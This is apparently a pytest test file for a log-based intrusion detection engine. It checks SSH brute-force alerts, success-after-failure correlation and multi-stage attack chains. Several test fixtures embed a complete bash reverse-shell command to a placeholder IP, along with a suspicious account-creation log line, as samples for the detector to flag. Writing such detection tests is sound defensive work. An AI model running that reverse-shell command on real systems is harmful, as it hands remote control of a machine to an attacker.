from app.services.detection_engine import detect_bruteforce, detect_security_incidents


def test_detect_bruteforce_threshold():
    events = [{"event_type": "failed_password", "source_ip": "192.0.2.10"} for _ in range(6)]
    alerts = detect_bruteforce(events)
    assert len(alerts) == 1
    assert alerts[0]["severity"] == "high"


def test_detect_security_incidents_correlates_success_after_bruteforce():
    events = [{"event_type": "failed_password", "source_ip": "192.0.2.10"} for _ in range(6)]
    events.append(
        {
            "event_type": "accepted_login",
            "source_ip": "192.0.2.10",
            "username": "root",
            "raw_message": "Accepted password for root from 192.0.2.10 port 22 ssh2",
        }
    )

    alerts = detect_security_incidents(events)

    assert any(alert["rule_id"] == "SSH_BRUTE_FORCE" for alert in alerts)
    success_alert = next(alert for alert in alerts if alert["rule_id"] == "SSH_BRUTE_FORCE_SUCCESS")
    assert success_alert["severity"] == "critical"
    assert success_alert["username"] == "root"


def test_detect_security_incidents_does_not_correlate_failures_after_success():
    events = [
        {
            "event_type": "accepted_login",
            "source_ip": "192.0.2.10",
            "username": "root",
            "line_number": 1,
            "raw_message": "Accepted password for root from 192.0.2.10 port 22 ssh2",
        }
    ]
    events.extend(
        {"event_type": "failed_password", "source_ip": "192.0.2.10", "line_number": line_number}
        for line_number in range(2, 8)
    )

    alerts = detect_security_incidents(events)

    assert not any(alert["rule_id"] == "SSH_BRUTE_FORCE_SUCCESS" for alert in alerts)


def test_detect_security_incidents_builds_multi_stage_alert():
    events = [{"event_type": "failed_password", "source_ip": "192.0.2.10"} for _ in range(6)]
    events.extend(
        [
            {
                "event_type": "accepted_login",
                "source_ip": "192.0.2.10",
                "username": "admin",
                "raw_message": "Accepted password for admin from 192.0.2.10 port 22 ssh2",
            },
            {
                "event_type": "sudo_activity",
                "username": "admin",
                "raw_message": "sudo: admin : COMMAND=/bin/bash -i >& /dev/tcp/198.51.100.1/4444 0>&1",
            },
            {
                "event_type": "reverse_shell",
                "username": "admin",
                "raw_message": "sudo: admin : COMMAND=/bin/bash -i >& /dev/tcp/198.51.100.1/4444 0>&1",
            },
            {
                "event_type": "user_created",
                "username": "backup",
                "raw_message": "useradd[2]: new user: name=backup, UID=1001",
            },
        ]
    )

    alerts = detect_security_incidents(events)

    assert any(alert["rule_id"] == "REVERSE_SHELL" for alert in alerts)
    chain_alert = next(alert for alert in alerts if alert["rule_id"] == "MULTI_STAGE_ATTACK")
    assert chain_alert["severity"] == "critical"


def test_detect_security_incidents_uses_secondary_tags():
    events = [
        {
            "event_type": "sudo_activity",
            "tags": ["sudo_activity", "reverse_shell"],
            "username": "admin",
            "raw_message": "sudo: admin : COMMAND=/bin/bash -i >& /dev/tcp/198.51.100.1/4444 0>&1",
        }
    ]

    alerts = detect_security_incidents(events)

    assert any(alert["rule_id"] == "SUDO_PRIVILEGE_ESCALATION" for alert in alerts)
    assert any(alert["rule_id"] == "REVERSE_SHELL" for alert in alerts)
